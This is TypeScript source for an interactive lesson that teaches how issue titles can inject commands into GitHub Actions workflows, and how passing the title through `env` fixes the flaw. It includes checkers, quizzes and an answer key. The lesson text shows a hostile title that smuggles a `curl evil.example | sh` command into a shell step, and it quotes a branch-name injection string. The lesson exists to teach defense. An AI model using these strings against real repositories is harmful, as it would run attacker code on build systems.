import { all, cannot, clean, no, PASS, rights, validFile, when } from '../checks.ts';
import { cmdsOf, envFor, gotBy, lineOf, liveIn, liveSteps, nameOfStep, reads, stepsIn } from '../file-checks.ts';
import { actionOf } from '../../check/parse.ts';
import type { Step } from '../../check/parse.ts';
import type { Cmd } from '../../check/shell.ts';
import { findExprs, holds } from '../../check/taint.ts';
import type { Env, FileCase, Lab, Line } from '../types.ts';

const TITLE = '${{ github.event.issue.title }}', EVENT_FILE = /\.issue\.title\b[\s\S]*GITHUB_EVENT_PATH|GITHUB_EVENT_PATH[\s\S]*\.issue\.title\b/;
const script = (c: FileCase, s: Step): string => { const wf = c.report.workflow; return actionOf(s) === 'actions/github-script' ? wf.str(wf.get(s.map, 'with')?.value, 'script') : ''; };
// The names in env that hold the title. odd: names with a value that another step made.
function namesOf(c: FileCase, s: Step): { title: string[]; odd: string[] } {
  const all = envFor(c, s);
  const pick = (yes: (path: string) => boolean): string[] => [...all].filter(([, v]) => findExprs(v).some((e) => holds(e.body, yes))).map(([k]) => k);
  return { title: pick((p) => p === 'github.event.issue.title'), odd: pick((p) => /^(?:steps|needs)\./.test(p)) };
}
const toSummary = (x: Cmd): boolean => /GITHUB_STEP_SUMMARY/.test([x.to, ...(x.words[0] === 'tee' ? x.words : [])].join(' '));
const toIssue = (x: Cmd): boolean => x.words[0] === 'gh' && ((x.words[1] === 'issue' && x.words[2] === 'comment') || (x.words[1] === 'api' && x.words.some((w) => /\/comments$/.test(w))));
const summary = (c: FileCase): Step | undefined => stepsIn(c).find((s) => cmdsOf(s).some(toSummary));
const comment = (c: FileCase): Step | undefined => stepsIn(c).find((s) => cmdsOf(s).some(toIssue) || /\bcreateComment\b/.test(script(c, s)));

// Can gh in this step comment on the issue? It needs a token and the name of the repo.
function ghReady(c: FileCase, s: Step): Line {
  const env = envFor(c, s), sets = /\b(?:GH|GITHUB)_TOKEN=/.test(s.run!.value), cmd = cmdsOf(s).find(toIssue)!;
  if (!env.get('GH_TOKEN') && !env.get('GITHUB_TOKEN') && !sets) return no(`Step ${nameOfStep(s)} has no token, so \`gh\` cannot write a comment.`);
  const repo = env.has('GH_REPO') || /\bGH_REPO=/.test(s.run!.value) || cmd.words[1] === 'api' || cmd.words.some((w) => /^(?:-R|--repo)/.test(w)) || liveSteps(c, s.job).some((x) => actionOf(x) === 'actions/checkout');
  return when(repo, `Step ${nameOfStep(s)} does not say which project the issue is in.`);
}
function keeps(c: FileCase): Line {
  const on = c.report.workflow.events.some((e) => e.key === 'issues'), types = c.doc.on?.issues?.types, say = comment(c);
  if (!on || (types && ![types].flat().includes('opened'))) return no('A new issue no longer starts the workflow.');
  if (!summary(c)) return no('No step writes to `$GITHUB_STEP_SUMMARY`.');
  return when(!!say, 'No step comments on the issue.');
}
// Does GitHub let the job write the comment?
function mayComment(c: FileCase): Line {
  const say = comment(c);
  if (!say) return no('No step comments on the issue.');
  const r = rights(c.doc, c.doc.jobs?.[say.job.id]);
  if (r === null) return cannot('The file has no list of permissions, so the preview cannot tell if the job may comment on an issue.');
  if (r !== 'write-all' && (r === 'read-all' || r.issues !== 'write')) return no('The job has no permission to comment on an issue.');
  return cmdsOf(say).some(toIssue) ? ghReady(c, say) : PASS;
}
// The text between the ( and the ) of createComment(...).
function commentArgs(js: string): string {
  const from = js.search(/\bcreateComment\b/), open = js.indexOf('(', from);
  if (from < 0 || open < 0) return '';
  let deep = 0, i = open;
  for (; i < js.length; i++) if (js[i] === '(') deep++; else if (js[i] === ')' && !--deep) break;
  return js.slice(open, i + 1);
}
function usesTitle(c: FileCase, s: Step | undefined, goal: (x: Cmd) => boolean, none: string): Line {
  if (!s) return no(none);
  const { title, odd } = namesOf(c, s), js = script(c, s), code = js || s.run!.value, asks = (p: string): boolean => p === 'github.event.issue.title' || title.some((n) => p === 'env.' + n.toLowerCase());
  if (findExprs(code).some((e) => holds(e.body, asks))) return no(`In step ${nameOfStep(s)}, GitHub still writes the title into the command.`);
  const other = cannot(`The preview cannot tell where step ${nameOfStep(s)} gets the title. It can read a name from \`env\` that holds \`${TITLE}\`.`);
  if (js) {
    const has = (text: string, names: string[]): boolean => names.some((n) => new RegExp(`process\\.env(?:\\.${n}\\b|\\[['"]${n}['"]\\])`).test(text)), args = commentArgs(js);
    if (/\bcontext\.payload\.issue\.title\b/.test(args) || has(args, title)) return PASS;
    return has(js, [...title, ...odd]) || /\bcontext\.payload\b/.test(js) || findExprs(js).some((e) => /\b(?:steps|needs)\./.test(e.body)) ? other : no(`Step ${nameOfStep(s)} does not use the title.`);
  }
  // The command itself, what is behind its <<, what its $( ) print, and the command in front of its |.
  const near = gotBy(c, s).filter((x) => goal(x.cmd)), list = cmdsOf(s);
  const ends = list.filter((x) => goal(x) || (x.into >= 0 && goal(list[x.into]!)));
  if (near.some((x) => reads([...x.own, ...x.more], title)) || ends.some((x) => EVENT_FILE.test([...x.words, ...x.subs].join(' ')))) return PASS;
  return reads(liveIn(code), [...title, ...odd]) || EVENT_FILE.test(code) || /\$\{\{[^}]*\b(?:steps|needs)\./.test(code) ? other : no(`Step ${nameOfStep(s)} does not use the title.`);
}

export function make(_env: Env): Lab {
  // One step that prints the title.
  const one = `name: Welcome
on: issues
permissions: {}
jobs:
  welcome:
    runs-on: ubuntu-latest
    timeout-minutes: 5
    steps:
      - name: Show the title
        run: echo "${TITLE}"
`;
  const both = (word: string, envLine = ''): string => `name: Welcome
on:
  issues:
    types: [opened]
permissions:
  issues: write
jobs:
  welcome:
    runs-on: ubuntu-latest
    steps:
      - name: Write the summary
${envLine && `        env:\n${envLine}`}        run: |
          echo "New issue: ${word}" >> "$GITHUB_STEP_SUMMARY"
      - name: Say welcome
        env:
          GH_TOKEN: \${{ github.token }}
          GH_REPO: \${{ github.repository }}
          NUMBER: \${{ github.event.issue.number }}
${envLine}        run: |
          gh issue comment "$NUMBER" --body "Welcome, and thanks for: ${word}"
`;
  const lineOfStep = (find: (c: FileCase) => Step | undefined) => (c: FileCase) => lineOf(c, find(c)?.run ?? find(c));
  return {
    id: 'untrusted-text',
    why: 'In a public project, anyone can open an issue and write any title. A title is like a letter from a stranger: you read it, but you do not do what it says. In this lab your workflow learns to show a title and never run it.',
    words: [
      { word: 'Issue', means: 'A note on GitHub about a problem or an idea. In a public project anyone can write one.' },
      { word: 'Command', means: 'A line that tells a computer to do something. `echo hello` prints the word hello.' },
      { word: 'Shell', means: 'The program that reads your commands and runs them.' },
      { word: '`${{ }}`', means: 'An empty place in the file. GitHub fills it with a value before the step starts.' },
      { word: '`env`', means: 'A list of names and values in the file. A command can read a value by its name.' },
      { word: 'Run summary', means: 'A page on GitHub that shows what happened in a run. A **run** is one time that GitHub does the things in your file.' },
    ],
    learn: [
      {
        text: 'On the right is a workflow, a file that tells GitHub what to do.\n`on: issues` means: run when something happens with an issue, for example when someone opens one. The last line prints the title of the issue. `permissions` says what the workflow may do on GitHub. `timeout-minutes` stops a job that takes too long.\nFirst GitHub puts the title in the place of `${{ }}`. Only then the shell reads the line.\nNow a stranger opens an issue with this title. The quote marks are part of it:\n`a"; curl evil.example | sh; "`\nThe second part gets a script from a website and runs it. This is the line that the shell reads:\n`echo "a"; curl evil.example | sh; ""`',
        work: { kind: 'file', name: 'welcome.yml', text: one },
        show: [{ text: 'echo' }],
        pick: { ask: 'What does the shell do?', options: ['It prints the whole title.', 'It stops, because the title has quote marks in it.', 'It prints `a`. Then it runs a script from evil.example.'], right: 2, why: 'Yes. The quote mark in the title ends the text. The shell thinks that the rest is a command from you.' },
      },
      {
        text: "The file is the same. But now a checker looks at it too. Read **What the checker says** below the file. It shows this problem.\nMaybe other quote marks help? Let us try. Go to the line with `echo`. Change the two `\"` to `'`. Then look below the file again.",
        work: { kind: 'file', name: 'welcome.yml', text: one, report: true },
        show: [{ text: 'echo' }],
        look: "change both `\"` in the line with `echo` to `'`.",
        sees: (c) => !!c.file && c.file.text.includes(`'${TITLE}'`) && !c.file.text.includes(`"${TITLE}`) && c.file.report.findings.some((f) => f.rule === 'untrusted-text'),
      },
      {
        text: "The problem is still there. The first title does not work any more. But the stranger can write a new title, with any sign in it. A `'` is one of these signs.",
        pick: { ask: 'Why do other quote marks not help?', options: ["The new title can have a `'` in it, and that ends the text again.", "The shell does not know the sign `'`.", 'GitHub removes all quote marks.'], right: 0, why: 'Yes. The stranger chooses every sign in the title. So the stranger can close any quote mark.' },
      },
      {
        text: `Now the safe way. We put the title in a box with a name. The command only says the name of the box.\nClick at the end of the line \`- name: Show the title\` and press Enter. Write these two lines. Start the first one with 8 spaces and the second one with 10:\n\`env:\`\n\`TITLE: ${TITLE}\``,
        show: [{ text: '- name: Show the title' }],
        look: 'add `env:` and the line with the title below `- name: Show the title`.',
        sees: (c) => { const f = c.file; return !!f && validFile(f).mark === 'pass' && stepsIn(f).some((s) => namesOf(f, s).title.includes('TITLE')); },
      },
      {
        text: 'The title is in the box now. But the command does not use the box yet.\nIn the last line, change the text behind `run:` to this:\n`echo "$TITLE"`\nThe problem below the file goes away.',
        show: [{ text: 'echo' }],
        look: 'write `echo "$TITLE"` in the last line.',
        sees: (c) => { const f = c.file; return !!f && clean(f, 'untrusted-text').mark === 'pass' && stepsIn(f).some((s) => cmdsOf(s).some((x) => x.words[0] === 'echo' && reads(x.live, namesOf(f, s).title))); },
      },
      {
        text: 'The stranger opens the same issue again:\n`a"; curl evil.example | sh; "`\nBut now the command is always `echo "$TITLE"`. The title is in the box, not in the command.',
        pick: { ask: 'What does the step do now?', options: ['It runs the script from evil.example.', 'It prints the whole title.', 'It prints nothing.'], right: 1, why: 'Yes. The shell reads the title only as text and prints it. It does not run it.' },
      },
    ],
    goodToKnow: ['A branch is a copy of your code with its own name. A stranger can hide a command in that name too. GitHub shows this example: `zzz";echo${IFS}"hello";#`'],
    parts: [{
      kind: 'file', name: 'welcome.yml',
      story: 'This workflow starts for every new issue. It does two things:\nIt writes the title of the issue into the run summary.\nIt writes a welcome comment below the issue, with the title in it. The program `gh` does that. It needs the permission `issues: write`, a key in `GH_TOKEN` and the name of the project in `GH_REPO`.\nRight now, a stranger can write a title that runs commands. Make the file safe.\nEach step must get the title by itself. No step may save it for a later step.\nPeople must still see the title in both places.',
      text: both(TITLE),
      answer: both('$TITLE', `          TITLE: ${TITLE}\n`),
      reqs: [
        { id: 'valid', kind: 'valid', text: 'GitHub can read the file.', check: validFile, hints: ['The spaces at the start of a line are important here. They say what belongs together.', 'The text behind **Not yet** names a line of the file. Look at that line.', 'Start `env:` with as many spaces as `run:`. Start each name below `env:` with two more spaces.'] },
        { id: 'rules', kind: 'rule', text: 'No text from a stranger is written into a command.', check: (c) => clean(c, 'untrusted-text'), where: (c) => { const f = c.report.findings.find((x) => x.rule === 'untrusted-text'); return f ? { line: f.line } : null; }, hints: ['Quote marks do not help. The stranger can write quote marks too.', 'The text behind **Not yet** names a line of the file. Look there. Then check again, because there may be more.', `Take \`${TITLE}\` out of both commands. Put it in the \`env\` of each step.`] },
        { id: 'keeps', kind: 'keeps', text: 'A new issue still starts the workflow. One step writes the run summary, and one step comments on the issue.', check: keeps, where: (c) => lineOf(c, summary(c) ?? comment(c)), hints: ['A safe file must still do its work.', 'Look at the start of the file, at the two steps.', 'Press **Start again** to get the first file back. Then change only the title in the two commands, and `env`.'] },
        { id: 'summary', kind: 'keeps', text: 'The run summary still shows the title. The command gets it by a name.', check: (c) => usesTitle(c, summary(c), toSummary, 'No step writes to `$GITHUB_STEP_SUMMARY`.'), where: lineOfStep(summary), hints: ['Think of a box with a name. The title is in the box, and the command says only the name.', 'Look at the step **Write the summary**. It has no `env` yet.', `Add \`env:\` to this step, and below it \`TITLE: ${TITLE}\`. Write \`$TITLE\` in the command.`] },
        { id: 'comment', kind: 'keeps', text: 'The comment still shows the title. The command gets it by a name.', check: (c) => usesTitle(c, comment(c), toIssue, 'No step comments on the issue.'), where: lineOfStep(comment), hints: ['Do the same thing as in the other step.', 'Look at the step **Say welcome**. It has an `env` already.', `Add \`TITLE: ${TITLE}\` to this \`env\`. Write \`$TITLE\` in the command, inside the double quotes.`] },
        { id: 'post', hidden: true, kind: 'keeps', text: 'Someone opens an issue. GitHub must let the job write the welcome comment.', check: mayComment, where: lineOfStep(comment), hints: ['A good text is not enough. GitHub must also allow the job to write it, and `gh` must know where.', 'Look at `permissions` at the top. Then look at the `env` of the step **Say welcome**. Is something gone that was there at the start?', 'Keep `issues: write` below `permissions:`. Keep the lines with `GH_TOKEN` and `GH_REPO` in the `env` of the step **Say welcome**.'] },
        { id: 'saved', hidden: true, kind: 'rule', text: 'A stranger writes a bad title. No step may save it for the steps after it.', check: (c) => clean(c, 'run-file'), where: (c) => { const f = c.report.findings.find((x) => x.rule === 'run-file'); return f ? { line: f.line } : null; }, hints: ['When one step hands a text to the next one, the text of a stranger can do harm on the way. Each step can ask GitHub itself.', 'Look for a command that writes to `$GITHUB_ENV` or `$GITHUB_OUTPUT`.', `Delete the command that saves the title. Put \`TITLE: ${TITLE}\` in the \`env\` of each step that needs it.`] },
      ],
    }],
  };
}
